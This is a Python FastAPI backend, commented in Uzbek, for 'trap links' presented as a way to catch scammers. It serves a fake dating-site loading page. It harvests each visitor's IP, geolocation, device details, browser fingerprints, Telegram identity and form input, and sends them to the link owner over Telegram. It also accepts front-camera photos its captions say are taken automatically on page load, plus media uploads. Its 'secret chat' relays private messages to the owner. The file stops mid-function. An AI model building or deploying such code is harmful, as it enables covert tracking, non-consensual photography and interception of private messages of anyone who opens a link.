"""
CyberShield UZ — tuzoq havola backend.
GET /t/<trap_id>: IP, Geo, User-Agent yig'adi va owner ga Telegram orqali xabar yuboradi.
IP bo'yicha rate limit: daqiqada N ta so'rov (DDoS himoya).
"""
import json
import logging
import os
import re
import sqlite3
import time
from collections import defaultdict
from pathlib import Path

import requests
from fastapi import FastAPI, Request, UploadFile, Form
from fastapi.responses import HTMLResponse, PlainTextResponse, JSONResponse
from pydantic import BaseModel

from services.report_store import save_report

logger = logging.getLogger(__name__)

# trap_id: faqat hex belgilar, 1–32 ta (bot 12 ta yaratadi)
TRAP_ID_PATTERN = re.compile(r"^[a-fA-F0-9]{1,32}$")
# slug: qiziqarli havola (masalan sovga-42, tanishuv-777)
SLUG_PATTERN = re.compile(r"^[a-zA-Z0-9][a-zA-Z0-9_-]{2,40}$")

DATA_DIR = Path(os.getenv("DATA_DIR", os.getenv("TRAP_DATA_DIR", "./data")))
BOT_TOKEN = os.getenv("BOT_TOKEN", os.getenv("API_TOKEN", ""))

# Tuzoq asosiy URL — xabar va alohida link forvard qilish uchun
TRAP_BASE_URL = (os.getenv("TRAP_BASE_URL", "") or "").rstrip("/")
# Havola yo'li: /t/ o'rniga /meet/, /profile/ (tanishuv sayti va h.k.)
TRAP_PATH = (os.getenv("TRAP_PATH", "t") or "t").strip().strip("/") or "t"
if not re.match(r"^[a-zA-Z0-9_-]+$", TRAP_PATH):
    TRAP_PATH = "t"

# Rate limit: IP uchun daqiqada maksimal kirishlar
TRAP_RATE_LIMIT_PER_MIN = int(os.getenv("TRAP_RATE_LIMIT_PER_MIN", "20"))
TRAP_RATE_WINDOW = int(os.getenv("TRAP_RATE_LIMIT_WINDOW", "60"))

_trap_hits: dict[str, list[float]] = defaultdict(list)

# Maxfiy suhbat: trap_id bo'yicha xabarlar (bir xil havolani ochgan hamma bir xonada)
_trap_chat_messages: dict[str, list[dict]] = defaultdict(list)
# Xonadagi qatnashchilar (client_id) — botga "N kishi" xabari uchun
_trap_chat_participants: dict[str, set[str]] = defaultdict(set)
_trap_chat_participants_notified: dict[str, int] = {}  # trap_id -> oxirgi bildirilgan son
TRAP_CHAT_MAX = 100


def _check_trap_rate_limit(ip: str) -> bool:
    """True = ruxsat, False = limit oshdi."""
    now = time.time()
    cutoff = now - TRAP_RATE_WINDOW
    _trap_hits[ip] = [t for t in _trap_hits[ip] if t > cutoff]
    if len(_trap_hits[ip]) >= TRAP_RATE_LIMIT_PER_MIN:
        return False
    _trap_hits[ip].append(now)
    return True


app = FastAPI(title="CyberShield Trap")


def _trap_chat_db_path():
    return DATA_DIR / "users.db"


def _init_trap_chat_table():
    """trap_chat_messages jadvali — xabarlar to'liq SQLite da saqlanadi, link bilan kirganlar ko'radi."""
    try:
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        db = _trap_chat_db_path()
        conn = sqlite3.connect(str(db))
        conn.execute(
            """CREATE TABLE IF NOT EXISTS trap_chat_messages
            (trap_id TEXT NOT NULL, msg_id TEXT NOT NULL, client_id TEXT, text TEXT, ts REAL,
             PRIMARY KEY (trap_id, msg_id))"""
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.exception("trap_chat table init: %s", e)


def _load_trap_chat_messages() -> None:
    """SQLite dan barcha xabarlarni yuklash — server qayta ishga tushganda ham xabarlar ko'rinadi."""
    try:
        if not _trap_chat_db_path().exists():
            return
        conn = sqlite3.connect(str(_trap_chat_db_path()))
        rows = conn.execute(
            "SELECT trap_id, msg_id, client_id, text, ts FROM trap_chat_messages ORDER BY trap_id, ts"
        ).fetchall()
        conn.close()
        by_trap: dict[str, list[dict]] = {}
        for trap_id, msg_id, client_id, text, ts in rows:
            by_trap.setdefault(trap_id, []).append({
                "id": msg_id, "client_id": client_id or "", "text": text or "", "ts": ts or 0
            })
        for tid, room in by_trap.items():
            _trap_chat_messages[tid] = room[-TRAP_CHAT_MAX:]
    except Exception as e:
        logger.exception("trap_chat load: %s", e)


def _save_trap_chat_message(resolved_trap_id: str, msg_id: str, client_id: str, text: str, ts: float) -> None:
    """Bitta xabarni SQLite ga yozish — barcha link bilan kirganlar ko'radi."""
    try:
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        conn = sqlite3.connect(str(_trap_chat_db_path()))
        conn.execute(
            "INSERT OR REPLACE INTO trap_chat_messages (trap_id, msg_id, client_id, text, ts) VALUES (?, ?, ?, ?, ?)",
            (resolved_trap_id, msg_id, client_id, text, ts),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("trap_chat save msg %s: %s", resolved_trap_id, e)


@app.on_event("startup")
def _startup_load_trap_chat():
    """Server ishga tushganda jadval yaratish va xabarlarni SQLite dan yuklash."""
    _init_trap_chat_table()
    _load_trap_chat_messages()


def _db_path():
    return DATA_DIR / "users.db"


def get_trap_row(identifier: str) -> tuple[int | None, str | None]:
    """traps jadvalidan identifier (trap_id yoki slug) bo'yicha owner_id va trap_id olish. (owner_id, trap_id) yoki (None, None)."""
    try:
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        if not _db_path().exists():
            return None, None
        conn = sqlite3.connect(str(_db_path()))
        row = conn.execute(
            "SELECT owner_id, trap_id FROM traps WHERE trap_id = ? OR slug = ?",
            (identifier, identifier),
        ).fetchone()
        conn.close()
        return (row[0], row[1]) if row else (None, None)
    except Exception as e:
        logger.exception("get_trap_row xato identifier=%s: %s", identifier, e)
        return None, None


def log_trap_event(trap_id: str, detail: str):
    """events jadvaliga trap_hit yozish."""
    try:
        if not _db_path().exists():
            return
        from datetime import datetime
        conn = sqlite3.connect(str(_db_path()))
        conn.execute(
            "INSERT INTO events (type, user_id, detail, created_at) VALUES (?, ?, ?, ?)",
            ("trap_hit", 0, f"{trap_id}:{detail}", datetime.utcnow().isoformat() + "Z"),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.exception("log_trap_event xato trap_id=%s: %s", trap_id, e)


def send_telegram(chat_id: int, text: str) -> bool:
    if not BOT_TOKEN:
        logger.warning("send_telegram: BOT_TOKEN yo'q")
        return False
    try:
        r = requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text, "disable_web_page_preview": True},
            timeout=10,
        )
        if r.status_code != 200:
            logger.error("Telegram sendMessage chat_id=%s status=%s: %s", chat_id, r.status_code, r.text[:200])
        return r.status_code == 200
    except Exception as e:
        logger.exception("send_telegram xato chat_id=%s: %s", chat_id, e)
        return False


def _valid_trap_identifier(identifier: str) -> bool:
    """Path segment trap_id (hex) yoki slug bo'lsa True."""
    return bool(TRAP_ID_PATTERN.match(identifier) or SLUG_PATTERN.match(identifier))


def _trap_landing_html(trap_id: str) -> str:
    """Firibgar uchun sohta sahifa — static/trap_landing.html yoki o'rnatilgan HTML. trap_id inject qilinadi."""
    static_file = Path(__file__).resolve().parent / "static" / "trap_landing.html"
    if static_file.is_file():
        try:
            html = static_file.read_text(encoding="utf-8")
            return html.replace("{{TRAP_ID}}", trap_id).replace("{{TRAP_PATH}}", TRAP_PATH)
        except Exception as e:
            logger.warning("trap_landing.html o'qilmadi: %s", e)
    fallback_html = """<!DOCTYPE html>
<html lang="uz">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tanishuvga kirish...</title>
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
  <link href="https://fonts.googleapis.com/css2?family=Outfit:wght@400;600&display=swap" rel="stylesheet">
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      font-family: 'Outfit', -apple-system, sans-serif;
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      background: linear-gradient(135deg, #0f172a 0%, #1e293b 50%, #0f172a 100%);
      color: #e2e8f0;
      padding: 1rem;
    }
    .card {
      max-width: 420px;
      width: 100%;
      background: rgba(30, 41, 59, 0.85);
      border: 1px solid rgba(148, 163, 184, 0.2);
      border-radius: 20px;
      padding: 2.5rem;
      text-align: center;
      box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.4);
    }
    .avatar {
      width: 72px;
      height: 72px;
      margin: 0 auto 1.5rem;
      background: linear-gradient(145deg, #3b82f6, #2563eb);
      border-radius: 50%;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 2rem;
      animation: pulse 2s ease-in-out infinite;
    }
    @keyframes pulse { 0%, 100% { opacity: 1; transform: scale(1); } 50% { opacity: 0.85; transform: scale(1.02); } }
    .spinner {
      width: 48px;
      height: 48px;
      margin: 1.25rem auto;
      border: 3px solid rgba(59, 130, 246, 0.2);
      border-top-color: #3b82f6;
      border-radius: 50%;
      animation: spin 0.9s linear infinite;
    }
    @keyframes spin { to { transform: rotate(360deg); } }
    h1 {
      font-size: 1.35rem;
      font-weight: 600;
      margin-bottom: 0.5rem;
      letter-spacing: -0.02em;
    }
    p {
      color: #94a3b8;
      font-size: 0.95rem;
      line-height: 1.5;
    }
    .bar {
      height: 4px;
      background: rgba(59, 130, 246, 0.2);
      border-radius: 2px;
      margin-top: 1.75rem;
      overflow: hidden;
    }
    .bar-fill {
      height: 100%;
      width: 35%;
      background: linear-gradient(90deg, #3b82f6, #60a5fa);
      border-radius: 2px;
      animation: load 2s ease-in-out infinite;
    }
    @keyframes load { 0% { width: 20%; } 50% { width: 70%; } 100% { width: 20%; } }
  </style>
</head>
<body>
  <div class="card">
    <div class="avatar">👋</div>
    <h1>Tanishuvga kirish</h1>
    <p>Tanishuv sessiyasi yuklanmoqda, biroz kuting...</p>
    <div class="spinner"></div>
    <div class="bar"><div class="bar-fill"></div></div>
  </div>
  <script>window.__TRAP_ID__ = "{{TRAP_ID}}"; window.__TRAP_PATH__ = "{{TRAP_PATH}}";</script>
</body>
</html>"""
    return fallback_html.replace("{{TRAP_ID}}", trap_id).replace("{{TRAP_PATH}}", TRAP_PATH)


@app.get("/webapp")
@app.get("/webapp/")
async def webapp_stub():
    """Agar WebApp shu serverda ishlamasa — 404 o'rniga tushunarli xabar."""
    html = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Hisobotlar</title></head><body style="font-family:sans-serif;padding:2rem;max-width:500px;margin:0 auto;">
    <h1>Hisobotlar (WebApp)</h1>
    <p>Bu server faqat tuzoq havolasini qo'llab-quvvatlaydi. Hisobotlar ro'yxati va WebApp uchun <strong>webapp_server.py</strong> ni alohida ishga tushiring (yoki WEBAPP_BASE_URL ni boshqa hostga yo'naltiring).</p>
    <p>Batafsil: <code>docs/ISHGA_TUSHIRISH_VA_TEST.md</code></p>
    </body></html>"""
    return HTMLResponse(html, status_code=503)


@app.get("/api/reports")
async def api_reports_stub():
    """WebApp API shu serverda yo'q bo'lsa — 503 va tushunarli xabar."""
    return JSONResponse(
        {"error": "WebApp shu serverda sozlanmagan", "detail": "webapp_server.py ni alohida ishga tushiring"},
        status_code=503,
    )


class TrapCollectBody(BaseModel):
    trap_id: str
    screen: str | None = None
    referrer: str | None = None
    time_on_page_sec: float | None = None
    form_data: dict | None = None
    language: str | None = None
    timezone: str | None = None
    is_mobile: bool | None = None
    chat_message: str | None = None
    # Fingerprint
    canvas_fp: str | None = None
    audio_fp: str | None = None
    webgl_vendor: str | None = None
    platform: str | None = None
    cookies: str | None = None
    languages: str | None = None
    color_depth: str | None = None
    touch_points: int | None = None
    connection_type: str | None = None
    connection_downlink: float | None = None
    connection_rtt: int | None = None
    # Telegram
    telegram_id: str | None = None
    telegram_name: str | None = None
    telegram_username: str | None = None
    # Battery
    battery_level: float | None = None
    battery_charging: str | None = None


@app.post("/api/trap_collect")
async def api_trap_collect(request: Request, body: TrapCollectBody):
    """Sohta sahifadan yig'ilgan ma'lumotlar (ekran, referrer, forma, fingerprint, Telegram). Owner ga Telegram orqali yuboriladi."""
    forwarded = request.headers.get("x-forwarded-for")
    ip = forwarded.split(",")[0].strip() if forwarded else (request.client.host if request.client else "?")
    if not _check_trap_rate_limit(ip):
        return JSONResponse({"ok": False, "error": "limit"}, status_code=429)
    if not _valid_trap_identifier(body.trap_id):
        return JSONResponse({"ok": False, "error": "invalid_trap"}, status_code=400)
    owner_id, resolved_trap_id = get_trap_row(body.trap_id)
    if not owner_id or not resolved_trap_id:
        return JSONResponse({"ok": False, "error": "not_found"}, status_code=404)

    # Fingerprint va Telegram ma'lumotlarini yig'ish
    fp_parts = []
    if body.canvas_fp:
        fp_parts.append(f"Canvas: {body.canvas_fp[:30]}")
    if body.audio_fp:
        fp_parts.append(f"Audio: {body.audio_fp}")
    if body.webgl_vendor:
        fp_parts.append(f"WebGL: {body.webgl_vendor[:50]}")
    if body.platform:
        fp_parts.append(f"Platform: {body.platform}")
    if body.languages:
        fp_parts.append(f"Tillar: {body.languages}")
    if body.telegram_id:
        fp_parts.append(f"Telegram ID: {body.telegram_id}")
        if body.telegram_name:
            fp_parts.append(f"Telegram Ism: {body.telegram_name}")
        if body.telegram_username:
            fp_parts.append(f"Telegram Username: @{body.telegram_username}")
    
    if body.form_data and any(body.form_data.values()):
        parts = ["✅ Firibgar ro'yxatdan o'tdi (forma to'ldirdi):\n", f"Trap: {resolved_trap_id}", f"IP: {ip}"]
    elif fp_parts:
        parts = ["🎨 Fingerprint ma'lumotlari:\n", f"Trap: {resolved_trap_id}", f"IP: {ip}"]
    else:
        parts = ["📋 Tuzoqda qo'shimcha ma'lumot:\n", f"Trap: {resolved_trap_id}", f"IP: {ip}"]
    
    if body.screen:
        parts.append(f"Ekran: {body.screen}")
    if body.referrer:
        parts.append(f"Referrer: {body.referrer[:200]}")
    if body.time_on_page_sec is not None:
        parts.append(f"Sahifada vaqt: {int(body.time_on_page_sec)} s")
    if body.language:
        parts.append(f"Til: {body.language}")
    if body.timezone:
        parts.append(f"Vaqt zonasi: {body.timezone}")
    if body.is_mobile is not None:
        parts.append("Mobil: " + ("Ha" if body.is_mobile else "Yo'q"))
    if body.chat_message:
        parts.append(f"Suhbat xabari: {body.chat_message[:300]}")
    if body.connection_type:
        parts.append(f"Tarmoq: {body.connection_type}")
    if body.battery_level is not None:
        battery_pct = int(body.battery_level * 100)
        charging = " (zaryad)" if body.battery_charging == "ha" else ""
        parts.append(f"Batareya: {battery_pct}%{charging}")
    
    if fp_parts:
        parts.append("")
        parts.extend(fp_parts)
    
    if body.form_data:
        parts.append("")
        for k, v in (body.form_data or {}).items():
            if v:
                parts.append(f"{k}: {str(v)[:150]}")
    
    msg = "\n".join(parts)
    send_telegram(owner_id, msg)

    report_data = {
        "trap_id": resolved_trap_id, 
        "ip": ip, 
        "screen": body.screen, 
        "referrer": body.referrer
    }
    if body.form_data:
        report_data["form_data"] = body.form_data
    if body.time_on_page_sec is not None:
        report_data["time_on_page_sec"] = body.time_on_page_sec
    if body.language:
        report_data["language"] = body.language
    if body.timezone:
        report_data["timezone"] = body.timezone
    if body.is_mobile is not None:
        report_data["is_mobile"] = body.is_mobile
    if body.chat_message:
        report_data["chat_message"] = body.chat_message
    # Fingerprint
    if body.canvas_fp:
        report_data["canvas_fp"] = body.canvas_fp
    if body.audio_fp:
        report_data["audio_fp"] = body.audio_fp
    if body.webgl_vendor:
        report_data["webgl_vendor"] = body.webgl_vendor
    if body.platform:
        report_data["platform"] = body.platform
    if body.languages:
        report_data["languages"] = body.languages
    if body.color_depth:
        report_data["color_depth"] = body.color_depth
    if body.touch_points:
        report_data["touch_points"] = body.touch_points
    if body.connection_type:
        report_data["connection_type"] = body.connection_type
    if body.connection_downlink:
        report_data["connection_downlink"] = body.connection_downlink
    if body.connection_rtt:
        report_data["connection_rtt"] = body.connection_rtt
    # Telegram
    if body.telegram_id:
        report_data["telegram_id"] = body.telegram_id
        report_data["telegram_name"] = body.telegram_name
        report_data["telegram_username"] = body.telegram_username
    # Battery
    if body.battery_level is not None:
        report_data["battery_level"] = body.battery_level
        report_data["battery_charging"] = body.battery_charging
    
    try:
        save_report(DATA_DIR, "trap", report_data)
    except Exception as e:
        logger.exception("save_report trap collect: %s", e)
    return JSONResponse({"ok": True})


# --- Maxfiy suhbat: ikki kishi bir xil havolada real vaqtda yozishadi ---
class TrapChatSendBody(BaseModel):
    trap_id: str
    client_id: str
    message: str


def _notify_participants_if_changed(owner_id: str, resolved_trap_id: str, participants: set[str]) -> None:
    """Xonadagi kishilar soni o'zgansa botga xabar yuborish."""
    n = len(participants)
    last = _trap_chat_participants_notified.get(resolved_trap_id, 0)
    if n != last and n > 0:
        _trap_chat_participants_notified[resolved_trap_id] = n
        if n == 1:
            send_telegram(owner_id, f"🔒 Maxfiy suhbat (Trap: {resolved_trap_id})\n1 kishi xonada. Havolani yana biriga yuboring — suhbat boshlanadi.")
        else:
            send_telegram(owner_id, f"🔒 Maxfiy suhbat (Trap: {resolved_trap_id})\n{n} kishi xonada — suhbat qilishmoqda.")


@app.post("/api/trap_chat_send")
async def api_trap_chat_send(request: Request, body: TrapChatSendBody):
    """Maxfiy suhbatda xabar yuborish. Bir xil trap_id (havola) ni ochgan hamma bir xonada, xabarni ko'radi."""
    if not body.message or not body.message.strip():
        return JSONResponse({"ok": False, "error": "empty"}, status_code=400)
    if not _valid_trap_identifier(body.trap_id):
        return JSONResponse({"ok": False, "error": "invalid_trap"}, status_code=400)
    owner_id, resolved_trap_id = get_trap_row(body.trap_id)
    if not owner_id or not resolved_trap_id:
        return JSONResponse({"ok": False, "error": "not_found"}, status_code=404)
    forwarded = request.headers.get("x-forwarded-for")
    ip = forwarded.split(",")[0].strip() if forwarded else (request.client.host if request.client else "?")
    if not _check_trap_rate_limit(ip):
        return JSONResponse({"ok": False, "error": "limit"}, status_code=429)
    # Qatnashchini ro'yxatga olish va botga "N kishi" xabari
    client_id_safe = (body.client_id or "").strip()[:64]
    if not re.match(r"^[a-zA-Z0-9_-]*$", client_id_safe):
        client_id_safe = re.sub(r"[^a-zA-Z0-9_-]", "", client_id_safe)[:64] or "unknown"
    _trap_chat_participants[resolved_trap_id].add(client_id_safe)
    _notify_participants_if_changed(owner_id, resolved_trap_id, _trap_chat_participants[resolved_trap_id])
    text = body.message.strip()[:2000]
    import uuid as uuid_mod
    msg_id = uuid_mod.uuid4().hex[:12]
    ts = time.time()
    room = _trap_chat_messages[resolved_trap_id]
    room.append({"id": msg_id, "client_id": client_id_safe, "text": text, "ts": ts})
    if len(room) > TRAP_CHAT_MAX:
        _trap_chat_messages[resolved_trap_id] = room[-TRAP_CHAT_MAX:]
    _save_trap_chat_message(resolved_trap_id, msg_id, client_id_safe, text, ts)
    send_telegram(owner_id, f"💬 Maxfiy suhbat (Trap: {resolved_trap_id})\nIP: {ip}\nXabar: {text[:200]}")
    return JSONResponse({"ok": True, "id": msg_id})


@app.get("/api/trap_chat_messages")
async def api_trap_chat_messages(trap_id: str, after: str | None = None, client_id: str | None = None):
    """Maxfiy suhbat xabarlarini olish (polling). after bo'lmasa — barcha xabarlar (yangi kirgan ikkinchi kishi ham avvalgi xabarlarni ko'radi). client_id — qatnashchi xonaga kirdi, botga 'N kishi' xabari."""
    if not _valid_trap_identifier(trap_id):
        return JSONResponse({"ok": False, "error": "invalid_trap"}, status_code=400)
    owner_id, resolved_trap_id = get_trap_row(trap_id)
    if not owner_id or not resolved_trap_id:
        return JSONResponse({"ok": False, "error": "not_found"}, status_code=404)
    if client_id:
        cid_safe = (client_id or "").strip()[:64]
        if re.match(r"^[a-zA-Z0-9_-]*$", cid_safe):
            _trap_chat_participants[resolved_trap_id].add(cid_safe)
        _notify_participants_if_changed(owner_id, resolved_trap_id, _trap_chat_participants[resolved_trap_id])
    room = list(_trap_chat_messages.get(resolved_trap_id, []))
    room.sort(key=lambda m: m.get("ts", 0))
    if after:
        for i, m in enumerate(room):
            if m.get("id") == after:
                room = room[i + 1:]
                break
    headers = {"Cache-Control": "no-store, no-cache", "Pragma": "no-cache"}
    return JSONResponse({"ok": True, "messages": room}, headers=headers)


@app.post("/api/trap_photo")
async def api_trap_photo(
    request: Request,
    trap_id: str = Form(...),
    file: UploadFile = None,
    is_auto: str = Form(None),
):
    """Avtomatik old kamera rasmini qabul qilish va egasiga Telegram orqali yuborish."""
    if not file or not file.filename:
        return JSONResponse({"ok": False, "error": "no_file"}, status_code=400)
    if not _valid_trap_identifier(trap_id):
        return JSONResponse({"ok": False, "error": "invalid_trap"}, status_code=400)
    owner_id, resolved_trap_id = get_trap_row(trap_id)
    if not owner_id or not resolved_trap_id:
        return JSONResponse({"ok": False, "error": "not_found"}, status_code=404)
    forwarded = request.headers.get("x-forwarded-for")
    ip = forwarded.split(",")[0].strip() if forwarded else (request.client.host if request.client else "?")
    if not _check_trap_rate_limit(ip):
        return JSONResponse({"ok": False, "error": "limit"}, status_code=429)
    ext = (os.path.splitext(file.filename or "")[1] or "").lower()
    if ext not in (".jpg", ".jpeg", ".png", ".webp"):
        ext = ".jpg"
    photo_dir = os.path.join(DATA_DIR, "photos")
    os.makedirs(photo_dir, exist_ok=True)
    safe_name = f"{resolved_trap_id}_{int(time.time())}_{os.urandom(4).hex()}{ext}"
    path = os.path.join(photo_dir, safe_name)
    try:
        content = await file.read()
        if len(content) > 10 * 1024 * 1024:
            return JSONResponse({"ok": False, "error": "file_too_large"}, status_code=413)
        with open(path, "wb") as f:
            f.write(content)
    except Exception as e:
        logger.exception("trap_photo save: %s", e)
        return JSONResponse({"ok": False, "error": "save_failed"}, status_code=500)
    
    # Avtomatik rasm (sahifa ochilganda) yoki qo'lda bosilganmi?
    is_auto_flag = is_auto == "1"
    if is_auto_flag:
        _send_telegram_photo(owner_id, path, resolved_trap_id, ip, auto=True)
    else:
        _send_telegram_photo(owner_id, path, resolved_trap_id, ip, auto=False)
    
    report_data = {"trap_id": resolved_trap_id, "ip": ip, "photo": safe_name, "is_auto": is_auto_flag}
    try:
        save_report(DATA_DIR, "trap", report_data)
    except Exception as e:
        logger.exception("save_report trap_photo: %s", e)
    return JSONResponse({"ok": True, "filename": safe_name})


def _send_telegram_photo(chat_id: int, photo_path: str, trap_id: str, ip: str, auto: bool = True) -> bool:
    """Telegram orqali rasm yuborish (sendPhoto API)."""
    if not BOT_TOKEN:
        logger.warning("_send_telegram_photo: BOT_TOKEN yo'q")
        return False
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        if auto:
            caption = (
                f"📸 Tuzoq — AVTOMATIK kamera rasm!\n\n"
                f"Trap: {trap_id}\n"
                f"IP: {ip}\n\n"
                f"Bu rasm firibgar havolani ochganda AVTOMATIK ravishda olindi."
            )
        else:
            caption = (
                f"📸 Tuzoq — kamera rasm (qo'lda bosilgan)!\n\n"
                f"Trap: {trap_id}\n"
                f"IP: {ip}\n\n"
                f"Bu rasm firibgar 'Video qo'ng'iroq' tugmasini bosganda olindi."
            )
        with open(photo_path, "rb") as f:
            files = {"photo": f}
            data = {"chat_id": chat_id, "caption": caption}
            r = requests.post(url, data=data, files=files, timeout=15)
        if r.status_code != 200:
            logger.error("sendPhoto chat_id=%s status=%s: %s", chat_id, r.status_code, r.text[:200])
            _notify_photo_failed(chat_id, trap_id, ip, auto)
            return False
        return True
    except Exception as e:
        logger.exception("_send_telegram_photo xato: %s", e)
        _notify_photo_failed(chat_id, trap_id, ip, auto)
        return False


def _notify_photo_failed(chat_id: int, trap_id: str, ip: str, auto: bool = True) -> bool:
    """Rasm yuborish xatosi haqida admin ga text xabar."""
    if auto:
        msg = (
            f"⚠️ Tuzoq — AVTOMATIK rasm yuborish xatosi!\n\n"
            f"Trap: {trap_id}\n"
            f"IP: {ip}\n\n"
            f"Rasm serverga keldi, lekin Telegram ga yuborish muvaffaqiyatsiz."
        )
    else:
        msg = (
            f"⚠️ Tuzoq — rasm yuborish xatosi (qo'lda)!\n\n"
            f"Trap: {trap_id}\n"
            f"IP: {ip}\n\n"
            f"Rasm serverga keldi, lekin Telegram ga yuborish muvaffaqiyatsiz."
        )
    return send_telegram(chat_id, msg)


@app.post("/api/trap_media_upload")
async def api_trap_media_upload(
    request: Request,
    trap_id: str = Form(...),
    file: UploadFile = None,
):
    """Tuzoq sahifasidan yuborilgan video/ovoz faylini qabul qilish va egasiga xabar yuborish."""
    if not file or not file.filename:
        return JSONResponse({"ok": False, "error": "no_file"}, status_code=400)
    if not _valid_trap_identifier(trap_id):
        return JSONResponse({"ok": False, "error": "invalid_trap"}, status_code=400)
    owner_id, resolved_trap_id = get_trap_row(trap_id)
    if not owner_id or not resolved_trap_id:
        return JSONResponse({"ok": False, "error": "not_found"}, status_code=404)
    forwarded = request.headers.get("x-forwarded-for")
    ip = forwarded.split(",")[0].strip() if forwarded else (request.client.host if request.client else "?")
    if not _check_trap_rate_limit(ip):
        return JSONResponse({"ok": False, "error": "limit"}, status_code=429)
    # Ruxsat etilgan kengaytmalar — boshqasi rad etiladi
    ext = (os.path.splitext(file.filename or "")[1] or "").lower()
    if ext not in (".webm", ".mp4", ".ogg", ".wav", ".mp3", ".m4a"):
        return JSONResponse({"ok": False, "error": "invalid_extension"}, status_code=400)
    media_dir = os.path.join(DATA_DIR, "media")
    os.makedirs(media_dir, exist_ok=True)
    safe_name = f"{resolved_trap_id}_{int(time.time())}_{os.urandom(4).hex()}{ext}"
    path = os.path.join(media_dir, safe_name)
    try:
        content = await file.read()
        if len(content) > 50 * 1024 * 1024:  # 50 MB
            return JSONResponse({"ok": False, "error": "file_too_large"}, status_code=413)
        with open(path, "wb") as f:
            f.write(content)
    except Exception as e:
        logger.exception("trap_media_upload save: %s", e)
        return JSONResponse({"ok": False, "error": "save_failed"}, status_code=500)
    send_telegram(owner_id, f"🎥 Media yuborildi (Trap: {resolved_trap_id})\nIP: {ip}\nFayl: {safe_name}")
    return JSONResponse({"ok": True, "filename": safe_name})


# Muhim: bu catch-all route oxirida bo'lishi kerak — /api/* route'lari undan oldin ro'yxatda.
@app.get("/{path_prefix}/{trap_id}", response_class=HTMLResponse)
async def trap_hit(path_prefix: str, trap_id: str, request: Request):
    """Firibgar havolaga kirdi — ma'lumot yig'ish va bildirishnoma. Havola vaqtincha emas: har bir kishi bosganda (firibgar boshqaga yuborgan bo'lsa ham) yangi IP/Geo yig'iladi va owner ga xabar ketadi."""
    if path_prefix != TRAP_PATH or not _valid_trap_identifier(trap_id):
        logger.warning("trap_hit: noto'g'ri path: %s / %s", path_prefix, trap_id[:50])
        return PlainTextResponse("Not Found", status_code=404)

    forwarded = request.headers.get("x-forwarded-for")
    ip = forwarded.split(",")[0].strip() if forwarded else (request.client.host if request.client else "?")
    if not _check_trap_rate_limit(ip):
        return PlainTextResponse("Too Many Requests", status_code=429)

    owner_id, resolved_trap_id = get_trap_row(trap_id)
    if not owner_id or not resolved_trap_id:
        return PlainTextResponse("Not Found", status_code=404)
    user_agent = request.headers.get("user-agent", "")

    # Qurilma ma'lumotlarini ajratish
    device_model = "?"
    os_version = "?"
    browser_info = "?"
    if "Android" in user_agent:
        os_match = re.search(r"Android\s*([\d.]+)", user_agent)
        os_version = os_match.group(1) if os_match else "?"
        model_match = re.search(r"([^;]+)\s+Build", user_agent)
        if not model_match:
            model_match = re.search(r";\s*([A-Za-z0-9_-]+)\s*[);]", user_agent)
        device_model = model_match.group(1) if model_match else "Android"
    elif "iPhone" in user_agent or "iOS" in user_agent:
        os_match = re.search(r"OS\s*([\d_]+)", user_agent)
        os_version = os_match.group(1).replace("_", ".") if os_match else "?"
        device_model = "iPhone"
    elif "Telegram" in user_agent:
        browser_info = "Telegram WebView"
    elif "Instagram" in user_agent:
        browser_info = "Instagram WebView"
    
    if "Telegram" in user_agent:
        browser_info = "Telegram WebView"
    elif "Instagram" in user_agent:
        browser_info = "Instagram WebView"
    elif "Chrome" in user_agent:
        chrome_match = re.search(r"Chrome/([\d.]+)", user_agent)
        browser_info = f"Chrome {chrome_match.group(1)}" if chrome_match else "Chrome"
    
    geo = ""
    city = ""
    country = ""
    isp = ""
    try:
        if ip and ip != "?" and not ip.startswith("127."):
            r = requests.get(f"http://ip-api.com/json/{ip}?fields=country,city,isp", timeout=3)
            if r.status_code == 200:
                d = r.json()
                country = d.get("country", "")
                city = d.get("city", "")
                isp = d.get("isp", "")
                if country:
                    geo = f"{country}, {city}, {isp}"
    except Exception as e:
        logger.warning("Geo so'rov xato ip=%s: %s", ip, e)

    # Vaqt
    from datetime import datetime
    local_time = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

    detail = f"IP={ip} | Geo={geo} | UA={user_agent[:80]}"
    report_data = {
        "trap_id": resolved_trap_id, 
        "ip": ip, 
        "geo": geo, 
        "user_agent": user_agent,
        "city": city,
        "country": country,
        "isp": isp,
        "device_model": device_model,
        "os_version": os_version,
        "browser_info": browser_info
    }
    try:
        save_report(DATA_DIR, "trap", report_data)
    except Exception as e:
        logger.exception("save_report trap xato: %s", e)

    log_trap_event(resolved_trap_id, detail)

    trap_link = f"{TRAP_BASE_URL}/{TRAP_PATH}/{trap_id}" if TRAP_BASE_URL else ""
    
    # Kuchaytirilgan birinchi xabar
    msg = (
        f"🚨 SHOSHILINCH! Yangi firibgar tuzoqqa tushdi!\n\n"
        f"📍 Trap ID: {resolved_trap_id}\n"
        f"🌍 IP: {ip}\n"
        f"🏙️ Shahar: {city or '—'}, {country or '—'}\n"
        f"📡 Provayder: {isp or '—'}\n"
        f"📱 Qurilma: {device_model}\n"
        f"🔧 OS: {os_version}\n"
        f"🌐 Brauzer: {browser_info}\n"
        f"⏰ Vaqt: {local_time}\n\n"
        f"📸 Kamera: AVTOMATIK rasm olinmoqda (100ms dan keyin)...\n"
        f"🆔 Telegram ID: agar Telegram dan ochsa, aniq ID raqam keladi\n"
        f"🎨 Fingerprint: Canvas + Audio + WebGL yig'ilmoqda"
    )
    if trap_link:
        msg += f"\n\n🔗 Havola:\n{trap_link}"
    
